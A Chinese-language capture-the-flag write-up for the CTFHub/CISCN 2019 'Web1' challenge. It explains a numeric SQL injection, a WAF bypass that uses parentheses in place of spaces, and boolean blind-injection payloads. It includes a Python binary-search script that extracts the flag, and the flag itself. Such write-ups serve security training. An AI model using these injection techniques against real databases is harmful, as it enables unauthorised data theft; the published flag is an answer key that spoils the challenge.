---
layout: null
---

### 题目名称：Web1

题目来源：CTFHub（原题：CISCN-2019-华北赛区-Day2-Web-Web1）

题目类别：Web

题目描述：

![Web1 首页](Ch-ph-wp33-1.jpg)

页面只有三行字和一个输入框，表单 POST 到 index.php，参数名是 id。

```html
<h3>All You Want Is In Table 'flag' and the column is 'flag'</h3>
<h3>Now, just give the id of passage</h3>
<form action="index.php" method="POST">
<input type="text" name="id">
<input type="submit">
</form>
```

第一行直接把目标说了：flag 在 flag 表，字段也叫 flag。

### 解题思路

先试几个普通 id：id=1 返回 Hello, glzjin wants a girlfriend.，id=0 和 id=3 往上都是 bool(false) 或者错误，说明只有 id=1 那行有数据，而且页面会把 content 打出来。

试 id=1' 返回 bool(false)，说明单引号把 SQL 打坏了，但 id 本身是数字型——因为 id=1 直接就能查出来。后面所有 payload 都不用加引号。

想直接 union 拿数据，结果页面回 SQL Injection Checked.，说明有 WAF。把空格、注释、加减乘、and、or、&&、|| 都试了一遍，全被拦；但 select、union、括号、等号、大于号都没被拦。

网上的题解里翻到了这题的源码，过滤用的是 stripos 判断，而 stripos 匹配在开头时返回 0，if(0) 是假，所以关键字放在开头反而不会被拦。不过真正的解法不需要钻这个空子，直接用括号代替空格就够了。

WAF 里没有拦括号，而 MySQL 里括号本身就能当分隔符，所以 select(flag)from(flag) 这样写完全合法，一个空格都不用。配合 id=1=(条件) 这种写法（= 左结合，等价于先算 id=1 再和条件比），就能把任意布尔条件变成「查不查得到 id=1」，而查得到会输出 Hello，查不到页面空白，于是就有了盲注的判据。

### 详细步骤

1. 试普通 id，确定行为

    ```
    id=1  →  Hello, glzjin wants a girlfriend.
    id=0  →  bool(false)
    id=1' →  bool(false)
    ```

    ![id=1 的回显](Ch-ph-wp33-2.jpg)

    ![bool(false)](Ch-ph-wp33-3.jpg)

    id=1 有内容，说明页面会打印 content；单引号会打坏 SQL，但正常数字能查，判定为数字型注入

2. 试 union，发现被 WAF 拦

    ```
    id=1 union select flag from flag   →  SQL Injection Checked.
    ```

    ![SQL Injection Checked](Ch-ph-wp33-4.jpg)

3. 摸 WAF 的边界，被拦的有

    ```
    空格  /**/  +  *  -  and  or  xor  not  &&  ||
    ```

    没被拦的有

    ```
    select  union  (  )  =  >  <  ^  %  十六进制
    ```

4. 关键一步：用括号代替空格

    ```sql
    select(flag)from(flag)
    ```

    MySQL 里括号本身就是分隔符，所以这串不需要任何空格，能直接执行

5. 构造布尔判据

    ```sql
    id=1=(1=1)   →  Hello（真）
    id=1=(1=2)   →  空白（假）
    ```

    原理是 = 左结合，(id=1)=(条件)，条件真时等价于 id=1 那行被查到

6. 取长度

    ```sql
    id=1=(length((select(flag)from(flag)))=32)
    ```

    从 1 试到 80，只有 32 返回 Hello，长度确认是 32

7. 逐字符二分取内容

    ```sql
    id=1=(ascii(substr((select(flag)from(flag)),1,1))>104)
    ```

    注意 substr 返回的是字符串，必须套 ascii() 再和数字比，否则是字符串比较，不是 ASCII 比较

    每一位在 32 到 126 之间二分，7 次请求定一个字，32 个字符共约 224 次请求

    ```python
    def oracle(val):
        body = "id=" + quote(val)
        return "Hello" in post(body)

    SUB = "(select(flag)from(flag))"
    for n in range(1, 80):
        if oracle("1=(length(%s)=%d)" % (SUB, n)):
            L = n
            break

    out = ""
    for n in range(1, L + 1):
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle("1=(ascii(substr(%s,%d,1))>%d)" % (SUB, n, mid)):
                lo = mid + 1
            else:
                hi = mid
        out += chr(lo)
    ```

    跑完得到 ctfhub{4d5e5275bdb8f0f5c04b0258}，获得flag

### Payload

```
id=1=(ascii(substr((select(flag)from(flag)),N,1))>M)
```

### flag

ctfhub{4d5e5275bdb8f0f5c04b0258}

### 总结&反思
